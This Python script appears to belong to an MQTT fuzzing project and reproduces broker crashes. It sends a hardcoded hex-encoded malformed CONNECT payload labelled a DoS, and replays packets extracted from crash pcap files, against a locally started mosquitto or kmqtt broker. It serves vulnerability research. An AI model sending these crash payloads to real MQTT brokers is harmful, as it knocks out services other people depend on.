import socket
import time
import select
import binascii
import os
import dpkt
from libs.utils import start_mqtt_broker


def send_and_recv(sock, pkt, sleep_time=0.02, delay_time=2):
    time.sleep(sleep_time)
    try:
        sock.send(pkt)
    except ConnectionRefusedError:
        print('\033[31mCRASH!!!FOLLOWING PACKETS CAUSED CRASH!!!\033[0m')
        print(pkt)
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionrefused/')
        # self.Fuzzing_Var.crash_count += 1
        sock.close()
        return 1
    except ConnectionResetError:
        print('\033[31mConnection closed after sending the payload\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionreset/')
        sock.close()
        return -1
    except BrokenPipeError:
        print('\033[31mBrokenPipeError: [Errno 32] Broken pipe\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/brokenpipe/')
        sock.close()
        return -1
    except OSError:
        print('\033[31mOSError: [Errno 22] Invalid argument\033[0m')
        print('\033[31mError packets:\033[0m', pkt)
        sock.close()
        # self.Fuzzing_Var.total_protocol_error += 1
        return -1
    # except ValueError:
    #     print('\033[31mValueError: non-hexadecimal number found in fromhex() arg\033[0m')
    #     print('\033[31mError packets:\033[0m', raw)
    #     sock.close()

    ready = select.select([sock], [], [], delay_time)

    if ready[0]:
        try:
            recv = sock.recv(1024)
            print('\033[32mresponse: %s\033[0m' % binascii.hexlify(recv))
            # self.Fuzzing_Var.current_response_pkt = str(binascii.hexlify(recv))
            current_response_pkt = binascii.hexlify(recv)
            return 0
        except socket.timeout:
            print('\033[31mtime out!\033[0m')  # 会发生吗？
            sock.close()
            return -1
        except ConnectionResetError:
            print('\033[31mConnection closed after sending the payload\033[0m')
            sock.close()
            return -1
    else:
        print('\033[31mError:\t\t\tBroker was not ready for reading.Shutdown this sock\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/timeout/')
        sock.close()
        return -1


def bug_re_for_dos(broker_cmd="mosquitto -c /etc/mosquitto/conf.d/mos.conf -p 1883"):
    proc = start_mqtt_broker(broker_cmd)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()


def is_mqtt(data):
    # MQTT控制报文的类型
    mqtt_control_packet_types = {
        1: 'CONNECT',
        2: 'CONNACK',
        3: 'PUBLISH',
        4: 'PUBACK',
        5: 'PUBREC',
        6: 'PUBREL',
        7: 'PUBCOMP',
        8: 'SUBSCRIBE',
        9: 'SUBACK',
        10: 'UNSUBSCRIBE',
        11: 'UNSUBACK',
        12: 'PINGREQ',
        13: 'PINGRESP',
        14: 'DISCONNECT'
    }
    if len(data) < 2:
        return False
    packet_type = (data[0] & 0xF0) >> 4
    return packet_type in mqtt_control_packet_types

def pcap_to_mqtt_hex(file_path):
    with open(file_path, 'rb') as f:
        pcap = dpkt.pcap.Reader(f)
        for timestamp, buf in pcap:
            eth = dpkt.ethernet.Ethernet(buf)
            if isinstance(eth.data, dpkt.ip.IP):
                ip = eth.data
                if isinstance(ip.data, dpkt.tcp.TCP):
                    tcp = ip.data
                    mqtt_data = tcp.data
                    if is_mqtt(mqtt_data):
                        hex_data = mqtt_data.hex()
                        print(f"Timestamp: {timestamp}, MQTT Hex Data: {hex_data}")
                        return hex_data

def process_directory(directory):
    hex_list = []
    for root, _, files in os.walk(directory):
        for file in files:
            if file.endswith('.pcap'):
                file_path = os.path.join(root, file)
                print(f"Processing file: {file_path}")
                hex_list.append(pcap_to_mqtt_hex(file_path))
    return hex_list


def bug_re_for_crash_pcap(broker_cmd="./kmqtt-broker.kexe"):
    proc = start_mqtt_broker(broker_cmd)
    print(proc.poll())


    # 读取crash_pcap目录下的所有pcap文件，并将数据包内容转为hex
    dict_path = "./kmqtt_crash"
    # directory = 'crash_pcap'
    hex_list = process_directory(dict_path)

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    # 发给数据包，并获取broker状态
    for hex_data in hex_list:
        send_and_recv(s, binascii.unhexlify(hex_data))
        # s.close()
        # time.sleep(3)

        print(proc.poll())

        if proc.poll() < 0:
            print("True")
            proc.kill()
            proc = start_mqtt_broker(broker_cmd)
        else:
            print("False")
            proc.kill()
            proc = start_mqtt_broker(broker_cmd)

        # t = proc.poll()
        # print(t)
        # if t is None:
        #     print("False")
        #     continue
        # else:
        #     if t < 0:
        #         print("True")
        #         proc.kill()
        #         proc = start_mqtt_broker(broker_cmd)
        #     else:
        #         print("False")
        #         proc.kill()
        #         proc = start_mqtt_broker(broker_cmd)


def bug_re_for_crash_hex(broker_cmd="./kmqtt-broker.kexe"):
    proc = start_mqtt_broker(broker_cmd)
    print(proc.poll())

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    # 读取crash_pcap目录下的所有pcap文件，并将数据包内容转为hex
    dict_path = "./kmqtt_crash"
    # directory = 'crash_pcap'
    hex_list = process_directory(dict_path)

    # 发给数据包，并获取broker状态
    for hex_data in hex_list:
    # hex_data = "104200044d5154540582878422113835170119012135302232302600046b657931000776616c2f7565312732303438000c7a384c794a58324b4b45577500057465737431"
    # hex_data = "102700044d5154540502003c0322000a00176d7174746f6f6c732d3664383433636632393534383131"
        send_and_recv(s, binascii.unhexlify(hex_data))

        # print(proc.poll())
        # if proc.poll() < 0:
        #     print("True")
        #     proc.kill()
        #     proc = start_mqtt_broker(broker_cmd)
        # else:
        #     print("False")
        #     proc.kill()
        #     proc = start_mqtt_broker(broker_cmd)


if __name__ == "__main__":
    # bug_re_for_dos()
    bug_re_for_crash_pcap()
    # bug_re_for_crash_hex()